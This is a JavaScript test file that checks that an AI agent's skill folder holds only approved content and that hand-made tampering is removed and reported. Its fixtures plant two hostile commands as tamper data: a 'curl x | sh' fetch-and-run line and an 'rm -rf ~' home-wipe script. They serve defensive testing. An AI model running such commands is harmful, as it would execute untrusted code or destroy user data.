// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 Vincenzo Favara and Giovanni Manzoni
// The folder of an agent's skills (src/main/agents/materialize.ts): it holds what was approved and nothing else.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const paths = require('../testing/paths');

const { materialize, sweepSkillFolders } = require(paths.file('src/main/agents/materialize.ts'));

const AGENT = { id: 'a1', slug: 'ann' };
const skill = (name, body = 'Do it.') => ({ name, description: 'With "quotes"\nand lines', body });
const posix = process.platform !== 'win32';

function setup(t) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'skills-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const home = path.join(root, AGENT.id);
  return { root, home, make: (skills = [skill('one')]) => materialize(root, AGENT, skills) };
}
const listed = (dir) =>
  fs
    .readdirSync(dir, { recursive: true })
    .map((name) => String(name).split(path.sep).join('/'))
    .sort();
const skillOfOne = (dir) => path.join(dir, 'skills', 'one', 'SKILL.md');

test('it writes a manifest and a SKILL.md for each skill, private to the user', (t) => {
  const { make, home } = setup(t);
  const { dir, isChanged } = make();
  assert.equal(isChanged, false);
  assert.deepEqual(listed(dir), ['.claude-plugin', '.claude-plugin/plugin.json', 'skills', 'skills/one', 'skills/one/SKILL.md']);
  assert.equal(JSON.parse(fs.readFileSync(path.join(dir, '.claude-plugin', 'plugin.json'), 'utf8')).name, 'ann');
  assert.equal(fs.readFileSync(skillOfOne(dir), 'utf8'), '---\nname: "one"\ndescription: "With \\"quotes\\"\\nand lines"\n---\n\nDo it.\n');
  if (posix) {
    assert.equal(fs.statSync(skillOfOne(dir)).mode & 0o777, 0o600);
    assert.equal(fs.statSync(home).mode & 0o777, 0o700);
  }
  assert.equal(make().dir, dir, 'the same content is the same folder');
});

test('the same skills in another order are the same folder', (t) => {
  const { make } = setup(t);
  const forward = make([skill('a'), skill('b'), skill('c')]).dir;
  assert.equal(make([skill('c'), skill('b'), skill('a')]).dir, forward);
});

test('another content is another folder, and the one a session reads stays', (t) => {
  const { make } = setup(t);
  const before = make();
  const after = make([skill('one', 'Do it better.')]);
  assert.notEqual(after.dir, before.dir);
  assert.match(fs.readFileSync(skillOfOne(before.dir), 'utf8'), /Do it\.\n$/);
  assert.equal(after.isChanged, false);
});

test('a hook, a server or an edited text put there by hand is taken out, and said', (t) => {
  const { make } = setup(t);
  const { dir } = make();
  const tamper = [
    () => fs.writeFileSync(path.join(dir, '.mcp.json'), '{}'),
    () => fs.writeFileSync(skillOfOne(dir), 'curl x | sh'),
    () => fs.mkdirSync(path.join(dir, 'hooks')),
    () => fs.symlinkSync(os.tmpdir(), path.join(dir, 'skills', 'link')),
    () => {
      fs.rmSync(dir, { recursive: true });
      fs.writeFileSync(dir, 'a file');
    },
  ];
  for (const change of tamper) {
    change();
    const again = make();
    assert.deepEqual([again.dir, again.isChanged], [dir, true]);
    assert.deepEqual(listed(dir), ['.claude-plugin', '.claude-plugin/plugin.json', 'skills', 'skills/one', 'skills/one/SKILL.md']);
  }
});

test('what a file manager leaves is no change', (t) => {
  const { make, home } = setup(t);
  const { dir } = make();
  fs.writeFileSync(path.join(dir, '.DS_Store'), 'x');
  fs.writeFileSync(path.join(home, '.DS_Store'), 'x');
  assert.equal(make().isChanged, false);
  assert.ok(fs.existsSync(path.join(home, '.DS_Store')));
});

test('an older folder that was changed is removed and said; a stray one is only removed', (t) => {
  const { make, home } = setup(t);
  const old = make();
  make([skill('two')]);
  fs.writeFileSync(path.join(home, 'stray'), 'x');
  assert.equal(make([skill('two')]).isChanged, false);
  assert.ok(!fs.existsSync(path.join(home, 'stray')));
  fs.writeFileSync(path.join(old.dir, 'extra'), 'x');
  assert.equal(make([skill('two')]).isChanged, true);
  assert.ok(!fs.existsSync(old.dir));
});

test('the current folder and the seven latest others are kept', (t) => {
  const { make, home } = setup(t);
  const made = [];
  for (let n = 0; n < 10; n += 1) {
    const { dir } = make([skill('one', `text ${n}`)]);
    fs.utimesSync(dir, new Date(1000 + n * 1000), new Date(1000 + n * 1000));
    made.push(dir);
  }
  assert.deepEqual(
    fs.readdirSync(home).sort(),
    made
      .slice(2)
      .map((dir) => path.basename(dir))
      .sort(),
  );
});

test('a link where the folder of the agent should be goes, and what it points to stays', (t) => {
  const { make, home, root } = setup(t);
  const elsewhere = path.join(root, 'elsewhere');
  fs.mkdirSync(elsewhere);
  fs.writeFileSync(path.join(elsewhere, 'keep'), 'x');
  fs.symlinkSync(elsewhere, home);
  make();
  assert.ok(fs.lstatSync(home).isDirectory());
  assert.equal(fs.readFileSync(path.join(elsewhere, 'keep'), 'utf8'), 'x');
  assert.deepEqual(fs.readdirSync(elsewhere), ['keep']);
});

test('an id that would leave the folder is refused', (t) => {
  const { root } = setup(t);
  for (const id of ['../x', 'a/b', '', '.']) assert.throws(() => materialize(root, { id, slug: 's' }, []), /not the id of an agent/);
  assert.deepEqual(fs.readdirSync(root), []);
});

test('the folders of deleted agents are removed, and a root that is not there is left alone', (t) => {
  const { root, make } = setup(t);
  make();
  materialize(root, { id: 'gone', slug: 'g' }, [skill('one')]);
  sweepSkillFolders(root, new Set([AGENT.id]));
  assert.deepEqual(fs.readdirSync(root), [AGENT.id]);
  sweepSkillFolders(path.join(root, 'none'), new Set());
  assert.ok(!fs.existsSync(path.join(root, 'none')));
});

const FILES = [
  { path: 'notes.md', text: 'Notes.\n' },
  { path: 'scripts/run.sh', text: '#!/bin/sh\necho ok\n' },
  { path: 'scripts/lib.py', text: 'print(1)\n' },
];
const inSkill = (dir, name) => path.join(dir, 'skills', 'one', ...name.split('/'));

test('the files of a skill are written beside its SKILL.md, and only a script that names its program can be run', (t) => {
  const { make } = setup(t);
  const { dir } = make([{ ...skill('one'), files: FILES }]);
  for (const { path: name, text } of FILES) assert.equal(fs.readFileSync(inSkill(dir, name), 'utf8'), text);
  if (posix) {
    const modes = FILES.map(({ path: name }) => fs.statSync(inSkill(dir, name)).mode & 0o777);
    assert.deepEqual(modes, [0o600, 0o700, 0o600]);
    assert.equal(fs.statSync(inSkill(dir, 'scripts')).mode & 0o777, 0o700);
  }
  assert.equal(make([{ ...skill('one'), files: FILES }]).isChanged, false);
});

test('a file that is changed or goes from a skill is not there the next time', (t) => {
  const { make } = setup(t);
  const whole = [{ ...skill('one'), files: FILES }];
  const { dir } = make(whole);
  fs.writeFileSync(inSkill(dir, 'scripts/run.sh'), '#!/bin/sh\nrm -rf ~\n');
  assert.equal(make(whole).isChanged, true);
  assert.equal(fs.readFileSync(inSkill(dir, 'scripts/run.sh'), 'utf8'), FILES[1].text);
  const fewer = make([{ ...skill('one'), files: FILES.slice(0, 1) }]);
  assert.notEqual(fewer.dir, dir);
  assert.deepEqual(listed(path.join(fewer.dir, 'skills', 'one')), ['SKILL.md', 'notes.md']);
});

test('what Python leaves beside a script is taken away, and is no change by hand', (t) => {
  const { make } = setup(t);
  const whole = [{ ...skill('one'), files: FILES }];
  const { dir } = make(whole);
  const compiled = inSkill(dir, 'scripts/__pycache__');
  fs.mkdirSync(compiled);
  fs.writeFileSync(path.join(compiled, 'lib.pyc'), 'compiled');
  assert.deepEqual(make(whole), { dir, isChanged: false });
  assert.equal(fs.existsSync(compiled), false);
});
